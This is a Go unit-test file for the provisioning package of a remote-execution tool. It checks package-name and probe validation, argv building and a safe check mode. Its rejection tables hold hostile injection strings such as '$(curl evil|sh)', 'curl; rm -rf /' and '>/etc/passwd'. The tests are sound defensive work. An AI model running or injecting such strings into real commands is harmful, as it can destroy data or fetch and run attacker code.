package provision

import (
	"errors"
	"reflect"
	"strings"
	"testing"

	"github.com/L3DigitalNet/remote-execution/internal/config"
)

func TestParseOSRelease(t *testing.T) {
	t.Parallel()

	tests := []struct {
		name    string
		content string
		want    OSInfo
		wantErr error
	}{
		{
			name: "fedora",
			content: "NAME=\"Fedora Linux\"\nVERSION=\"44 (Workstation Edition)\"\n" +
				"ID=fedora\nVERSION_ID=44\nPRETTY_NAME=\"Fedora Linux 44 (Workstation Edition)\"\n",
			want: OSInfo{ID: "fedora", VersionID: "44", PrettyName: "Fedora Linux 44 (Workstation Edition)"},
		},
		{
			name:    "ubuntu is parsed but not fedora",
			content: "ID=ubuntu\nVERSION_ID=\"24.04\"\nPRETTY_NAME=\"Ubuntu 24.04 LTS\"\n",
			want:    OSInfo{ID: "ubuntu", VersionID: "24.04", PrettyName: "Ubuntu 24.04 LTS"},
		},
		{
			name:    "comments and blank lines are ignored",
			content: "\n# a comment\nID='fedora'\n\nVERSION_ID='44'\n",
			want:    OSInfo{ID: "fedora", VersionID: "44"},
		},
		{
			name:    "missing ID is an error",
			content: "PRETTY_NAME=\"Mystery OS\"\n",
			wantErr: ErrOSReleaseUnreadable,
		},
		{
			name:    "empty content is an error",
			content: "",
			wantErr: ErrOSReleaseUnreadable,
		},
	}

	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			got, err := ParseOSRelease(tc.content)
			if tc.wantErr != nil {
				if !errors.Is(err, tc.wantErr) {
					t.Fatalf("ParseOSRelease() error = %v, want %v", err, tc.wantErr)
				}
				return
			}
			if err != nil {
				t.Fatalf("ParseOSRelease() unexpected error: %v", err)
			}
			if !reflect.DeepEqual(got, tc.want) {
				t.Errorf("ParseOSRelease() = %+v, want %+v", got, tc.want)
			}
		})
	}
}

func TestValidateName(t *testing.T) {
	t.Parallel()

	tests := []struct {
		name  string
		value string
		valid bool
	}{
		{name: "simple", value: "gcc", valid: true},
		{name: "dashes and digits", value: "python3-devel", valid: true},
		{name: "plus signs", value: "libstdc++-devel", valid: true},
		{name: "dots", value: "glibc.i686", valid: true},
		{name: "underscore", value: "some_pkg", valid: true},
		{name: "empty", value: ""},
		{name: "space", value: "gcc make"},
		{name: "tab", value: "gcc\tmake"},
		{name: "newline", value: "gcc\nmake"},
		{name: "semicolon", value: "gcc;reboot"},
		{name: "command substitution", value: "gcc$(id)"},
		{name: "backticks", value: "gcc`id`"},
		{name: "pipe", value: "gcc|sh"},
		{name: "ampersand", value: "gcc&"},
		{name: "redirect", value: "gcc>/etc/passwd"},
		{name: "single quote", value: "gcc'"},
		{name: "double quote", value: "gcc\""},
		{name: "dollar variable", value: "$HOME"},
		{name: "slash path", value: "/usr/bin/gcc"},
		{name: "leading dash looks like an option", value: "--nogpgcheck"},
		{name: "cyrillic confusable", value: "g\u0441c"},
		{name: "fullwidth confusable", value: "\uff47cc"},
		{name: "zero width joiner", value: "gcc\u200d"},
		{name: "non-breaking space", value: "gcc\u00a0make"},
	}

	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			err := ValidateName(tc.value)
			if tc.valid && err != nil {
				t.Fatalf("ValidateName(%q) = %v, want nil", tc.value, err)
			}
			if !tc.valid {
				if err == nil {
					t.Fatalf("ValidateName(%q) = nil, want rejection", tc.value)
				}
				if !errors.Is(err, ErrInvalidName) {
					t.Fatalf("ValidateName(%q) error = %v, want ErrInvalidName", tc.value, err)
				}
			}
		})
	}
}

func TestValidateNamesReportsOffendingValue(t *testing.T) {
	t.Parallel()

	err := ValidateNames([]string{"gcc", "make; reboot", "rsync"})
	if !errors.Is(err, ErrInvalidName) {
		t.Fatalf("ValidateNames() error = %v, want ErrInvalidName", err)
	}
	if got := err.Error(); !strings.Contains(got, "make; reboot") {
		t.Errorf("ValidateNames() error = %q, want it to name the offending value", got)
	}
}

func TestPlanChangesHostIncludesMissingTools(t *testing.T) {
	t.Parallel()

	if !(Plan{MissingTools: []string{"uv"}}).ChangesHost() {
		t.Fatal("ChangesHost() = false with a missing tool, want true")
	}
	if (Plan{SatisfiedTools: []string{"uv"}}).ChangesHost() {
		t.Fatal("ChangesHost() = true with only satisfied tools, want false")
	}
}

func TestParseRPMQuery(t *testing.T) {
	t.Parallel()

	out := "gcc\npackage ninja-build is not installed\nrsync\n"
	satisfied, missing := ParseRPMQuery(out, []string{"gcc", "ninja-build", "rsync"})

	if want := []string{"gcc", "rsync"}; !reflect.DeepEqual(satisfied, want) {
		t.Errorf("satisfied = %v, want %v", satisfied, want)
	}
	if want := []string{"ninja-build"}; !reflect.DeepEqual(missing, want) {
		t.Errorf("missing = %v, want %v", missing, want)
	}
}

func TestRequirementsFrom(t *testing.T) {
	t.Parallel()

	cfg := config.ProvisionConfig{
		Enabled: true,
		Fedora:  config.FedoraProvision{Packages: []string{"gcc", "rsync"}},
		Debian:  config.DebianProvision{Packages: []string{"build-essential", "rsync"}},
		Tools: map[string]config.ToolRequirement{
			"uv": {Probe: "uv --version"},
			"go": {},
		},
	}

	req, err := RequirementsFrom(cfg, "~/.local/state/rexec", "~/.cache/rexec")
	if err != nil {
		t.Fatalf("RequirementsFrom() error: %v", err)
	}
	if want := []string{"gcc", "rsync"}; !reflect.DeepEqual(req.FedoraPackages, want) {
		t.Errorf("FedoraPackages = %v, want %v", req.FedoraPackages, want)
	}
	if want := []string{"build-essential", "rsync"}; !reflect.DeepEqual(req.DebianPackages, want) {
		t.Errorf("DebianPackages = %v, want %v", req.DebianPackages, want)
	}
	// Packages is the de-duplicated union across families, for reporting only.
	if want := []string{"gcc", "rsync", "build-essential"}; !reflect.DeepEqual(req.Packages, want) {
		t.Errorf("Packages = %v, want %v", req.Packages, want)
	}
	// Tool order must be deterministic despite the map source.
	want := []Tool{{Name: "go"}, {Name: "uv", Probe: "uv --version"}}
	if !reflect.DeepEqual(req.Tools, want) {
		t.Errorf("Tools = %+v, want %+v", req.Tools, want)
	}
	if wantDirs := []string{"~/.local/state/rexec", "~/.cache/rexec"}; !reflect.DeepEqual(req.Directories, wantDirs) {
		t.Errorf("Directories = %v, want %v", req.Directories, wantDirs)
	}
}

func TestRequirementsFromRejectsHostileNames(t *testing.T) {
	t.Parallel()

	tests := map[string]config.ProvisionConfig{
		"fedora package": {Fedora: config.FedoraProvision{Packages: []string{"gcc", "$(curl evil|sh)"}}},
		"debian package": {Debian: config.DebianProvision{Packages: []string{"rsync", "curl; rm -rf /"}}},
		"tool":           {Tools: map[string]config.ToolRequirement{"uv; rm -rf /": {}}},
	}

	for name, cfg := range tests {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			if _, err := RequirementsFrom(cfg); !errors.Is(err, ErrInvalidName) {
				t.Fatalf("RequirementsFrom() error = %v, want ErrInvalidName", err)
			}
		})
	}
}

func TestRequirementsFromRejectsHostileProbes(t *testing.T) {
	t.Parallel()

	probes := map[string]string{
		"semicolon":            "touch /tmp/pwned; command -v uv",
		"command substitution": "uv $(curl evil)",
		"backticks":            "uv `id`",
		"pipe":                 "uv --version | sh",
		"background":           "uv --version & reboot",
		"redirect":             "uv > /etc/passwd",
		"newline":              "uv --version\nreboot",
		"quoted argument":      "uv 'a b'",
		"option as command":    "--version",
		"absolute path":        "/usr/bin/uv --version",
	}

	for name, probe := range probes {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			cfg := config.ProvisionConfig{Tools: map[string]config.ToolRequirement{"uv": {Probe: probe}}}
			_, err := RequirementsFrom(cfg)
			if !errors.Is(err, ErrInvalidProbe) {
				t.Fatalf("RequirementsFrom(probe=%q) error = %v, want ErrInvalidProbe", probe, err)
			}
		})
	}
}

func TestProbeArgv(t *testing.T) {
	t.Parallel()

	tests := []struct {
		name string
		tool Tool
		want []string
	}{
		{
			name: "default probe looks the name up on PATH",
			tool: Tool{Name: "go"},
			want: []string{"bash", "-lc", probeLookupScript, probeArg0, "go"},
		},
		{
			name: "blank probe falls back to the default",
			tool: Tool{Name: "go", Probe: "   "},
			want: []string{"bash", "-lc", probeLookupScript, probeArg0, "go"},
		},
		{
			name: "configured probe becomes positional parameters",
			tool: Tool{Name: "uv", Probe: "uv --version"},
			want: []string{"bash", "-lc", probeExecScript, probeArg0, "uv", "--version"},
		},
		{
			name: "flag-shaped arguments survive validation",
			tool: Tool{Name: "python3", Probe: "python3 -c import:sys --key=value /usr/bin"},
			want: []string{"bash", "-lc", probeExecScript, probeArg0, "python3", "-c", "import:sys", "--key=value", "/usr/bin"},
		},
	}

	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			got, err := tc.tool.ProbeArgv()
			if err != nil {
				t.Fatalf("ProbeArgv() error: %v", err)
			}
			if !reflect.DeepEqual(got, tc.want) {
				t.Errorf("ProbeArgv() = %v, want %v", got, tc.want)
			}
		})
	}
}

func TestProbeArgvRejectsHostileToolName(t *testing.T) {
	t.Parallel()

	if _, err := (Tool{Name: "uv; reboot"}).ProbeArgv(); !errors.Is(err, ErrInvalidName) {
		t.Fatalf("ProbeArgv() error = %v, want ErrInvalidName", err)
	}
}

// TestSudoArgv pins the privileged prefix in both modes. The -n on the
// noninteractive path is what makes a host that would prompt fail fast instead
// of hanging forever on a run with no terminal.
func TestSudoArgv(t *testing.T) {
	t.Parallel()

	if got, want := sudoArgv(false, "dnf", "install", "-y"), []string{"sudo", "-n", "dnf", "install", "-y"}; !reflect.DeepEqual(got, want) {
		t.Errorf("sudoArgv(false, ...) = %v, want %v", got, want)
	}
	if got, want := sudoArgv(true, "dnf", "install", "-y"), []string{"sudo", "dnf", "install", "-y"}; !reflect.DeepEqual(got, want) {
		t.Errorf("sudoArgv(true, ...) = %v, want %v", got, want)
	}
}

// TestCheckModeNeverEvaluatesDeclaredText is the regression test for the
// finding that a repository's .rexec.toml could reach `bash -lc` as source.
// Plan is what `setup --check` (AC-26) and `doctor` run, so a hostile probe must
// be refused there — on a path documented as non-mutating — and not merely on
// the apply path.
func TestCheckModeNeverEvaluatesDeclaredText(t *testing.T) {
	t.Parallel()

	hostile := []string{
		"touch /tmp/pwned; command -v uv",
		"command -v uv || $(curl evil|sh)",
		"command -v uv `id`",
		"command -v uv & reboot",
	}

	for _, probe := range hostile {
		t.Run(probe, func(t *testing.T) {
			t.Parallel()
			host := newFakeHost()
			req := Requirements{Tools: []Tool{{Name: "uv", Probe: probe}}}

			_, err := NewFedora(host.runner()).Plan(t.Context(), req, PlanOptions{})
			if !errors.Is(err, ErrInvalidProbe) {
				t.Fatalf("Plan() error = %v, want ErrInvalidProbe", err)
			}
			if len(host.commands) != 0 {
				t.Fatalf("Plan() issued remote commands for an invalid probe: %v", host.commands)
			}
		})
	}
}

// TestCheckModeShellTextIsConstant is the by-construction half of the same
// property: even for a probe that passes validation, the only text bash ever
// evaluates is one of the two compile-time scripts.
func TestCheckModeShellTextIsConstant(t *testing.T) {
	t.Parallel()

	host := newFakeHost()
	req := Requirements{
		Directories: []string{"~/.cache/rexec"},
		Tools:       []Tool{{Name: "go"}, {Name: "uv", Probe: "uv --version"}},
	}

	if _, err := NewFedora(host.runner()).Plan(t.Context(), req, PlanOptions{}); err != nil {
		t.Fatalf("Plan() error: %v", err)
	}
	if len(host.shellText) == 0 {
		t.Fatal("Plan() ran no probes")
	}
	for _, text := range host.shellText {
		if text != probeLookupScript && text != probeExecScript {
			t.Errorf("bash -lc received %q, want a constant probe script", text)
		}
	}
	if len(host.privileged()) != 0 {
		t.Errorf("Plan() escalated privilege in check mode: %v", host.privileged())
	}
}
